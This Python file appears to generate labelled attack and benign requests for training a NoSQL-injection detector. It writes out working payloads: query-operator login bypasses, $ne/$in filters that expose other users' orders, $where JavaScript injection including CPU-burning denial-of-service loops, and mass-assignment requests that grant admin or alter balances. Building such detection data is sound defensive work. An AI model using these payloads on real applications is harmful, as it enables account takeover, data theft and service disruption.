"""Attack and benign request generators.

Identities: attacker = user 1 (knows own password), victim = user 0 (an admin).
Each attack instance = dict(id, family, category, endpoint, req).
Literal values are randomised per seed so that ML train/test splits are not trivially identical.
"""
import random

from data_gen import password, username

ATTACKER_ID, VICTIM_ID = 1, 0
ATTACKER, VICTIM = username(ATTACKER_ID), username(VICTIM_ID)


def _rs(rnd, k=6):
    return "".join(rnd.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=k))


# ---------- C1: authentication bypass via query-operator injection (endpoint: login) ----------
def _c1(rnd):
    r = _rs(rnd)
    pw_ops = {
        "ne": {"$ne": r}, "gt": {"$gt": ""}, "gte": {"$gte": ""}, "regex": {"$regex": ".*"},
        "exists": {"$exists": True}, "nin": {"$nin": [r]}, "not_eq": {"$not": {"$eq": r}},
        "type": {"$type": "string"}, "lt": {"$lt": "~"}, "regex_hex": {"$regex": "^[0-9a-f]"},
    }
    user_forms = {
        "victim": VICTIM, "any_ne": {"$ne": None}, "prefix": {"$regex": "^" + VICTIM[:3]},
        "in": {"$in": [VICTIM, r]},
    }
    out = []
    for pk, pv in pw_ops.items():
        for uk, uv in user_forms.items():
            out.append((f"C1_{pk}_{uk}", "auth_bypass", "login", {"username": uv, "password": pv}))
    return out


# ---------- C2: data exfiltration / horizontal privilege escalation (endpoint: my_orders) ----------
def _c2(rnd):
    n = rnd.randint(2, 50)
    forms = {
        "ne": {"$ne": ATTACKER_ID}, "gt": {"$gt": -rnd.randint(1, 9)}, "gte": {"$gte": 0},
        "in": {"$in": list(range(n))}, "nin": {"$nin": [ATTACKER_ID]}, "exists": {"$exists": True},
        "type": {"$type": "int"}, "not": {"$not": {"$eq": ATTACKER_ID}}, "lt": {"$lt": 10 ** 9},
        "mod": {"$mod": [2, 0]},
    }
    out = [(f"C2_{k}", "exfiltration", "my_orders", {"user_id": v}) for k, v in forms.items()]
    out += [(f"C2_status_{k}", "exfiltration", "my_orders", {"user_id": v, "status": {"$ne": _rs(rnd)}})
            for k, v in list(forms.items())[:4]]
    return out


# ---------- C3: server-side JavaScript injection via $where (endpoint: find_user) ----------
def _c3(rnd):
    r = _rs(rnd)
    k = rnd.randint(1, 9)
    forms = {
        "tautology": "' || '1'=='1",
        "true": "' || true || '",
        "role": "' || this.role=='admin' || '",
        "balance": f"{r}' || this.balance > {k} || '",
        "regexjs": "' || /.*/.test(this.username) || '",
        "concat": "' + '' || 1==1 || '",
        "notequal": f"' || this.username != '{r}",
        "len": "' || this.username.length > 0 || '",
        "dos": "' || (this._id==1 && (function(){var d=new Date();while(new Date()-d<800){}})()) || '",
        "dos2": f"{r}' || (this._id==2 && (function(){{var i=0;while(i<3e7){{i++}}}})()) || '",
    }
    return [(f"C3_{k_}", "dos" if k_.startswith("dos") else "js_injection", "find_user", {"name": v})
            for k_, v in forms.items()]


# ---------- C4: mass assignment / integrity violation (endpoint: update_profile) ----------
def _c4(rnd):
    amt = rnd.randint(10_000, 999_999)
    me = ATTACKER_ID
    forms = {
        "role": (me, {"role": "admin"}),
        "balance": (me, {"balance": amt}),
        "neg_balance": (me, {"balance": -amt}),
        "new_field": (me, {"isAdmin": True}),
        "type_confusion": (me, {"balance": str(amt)}),
        "idor_ne": ({"$ne": me}, {"display_name": _rs(rnd)}),
        "filter_gt": ({"$gt": -1}, {"balance": amt}),
        "filter_in_victim": ({"$in": [VICTIM_ID]}, {"email": f"{_rs(rnd)}@evil.test"}),
        "dotted": (me, {"role.x": 1}),
        "mixed": (me, {"display_name": _rs(rnd), "role": "admin"}),
    }
    return [(f"C4_{k}", "mass_assignment", "update_profile", {"user_id": u, "fields": f})
            for k, (u, f) in forms.items()]


def attacks(seed: int):
    rnd = random.Random(seed)
    out = []
    for gen in (_c1, _c2, _c3, _c4):
        for fam, cat, ep, req in gen(rnd):
            out.append({"id": f"{fam}#{seed}", "family": fam, "category": cat, "endpoint": ep, "req": req})
    return out


# ---------- Benign traffic (includes "tricky" but legitimate inputs) ----------
TRICKY_NAMES = ["O'Brien", "Tom == Jerry", "a||b", "ne_where_fan", "Price $5 deal", "regex_lover",
                "José", "李明", "x && y", "return-of-jedi", "true.believer", "$ally"]
TRICKY_SEARCH = ["c++", "o'neil", "$5", "a.b", "[x]", "chen", "dev", "\\d", "a|b", "tan"]


def benign(seed: int, n: int, n_users: int):
    rnd = random.Random(seed + 1000)
    out = []
    for i in range(n):
        u = rnd.randrange(2, n_users)
        kind = rnd.random()
        tricky = rnd.random() < 0.2
        if kind < 0.35:
            pw = password(u) if rnd.random() < 0.8 else _rs(rnd, 10)
            out.append(("login", {"username": username(u), "password": pw}, False))
        elif kind < 0.6:
            req = {"user_id": u}
            if rnd.random() < 0.5:
                req["status"] = rnd.choice(["paid", "shipped", "refunded"])
            out.append(("my_orders", req, False))
        elif kind < 0.75:
            name = rnd.choice(TRICKY_NAMES) if tricky else username(u)
            out.append(("find_user", {"name": name}, tricky))
        elif kind < 0.9:
            dn = rnd.choice(TRICKY_NAMES) if tricky else f"User {_rs(rnd, 4)}"
            fields = {"display_name": dn}
            if rnd.random() < 0.3:
                fields["email"] = f"{username(u)}+{_rs(rnd, 3)}@example.com"
            out.append(("update_profile", {"user_id": u, "fields": fields}, tricky))
        else:
            q = rnd.choice(TRICKY_SEARCH) if tricky else username(u)[:4]
            out.append(("search", {"q": q}, tricky))
    return [{"id": f"B{i}#{seed}", "family": "benign", "category": "benign", "endpoint": ep, "req": req,
             "tricky": t} for i, (ep, req, t) in enumerate(out)]
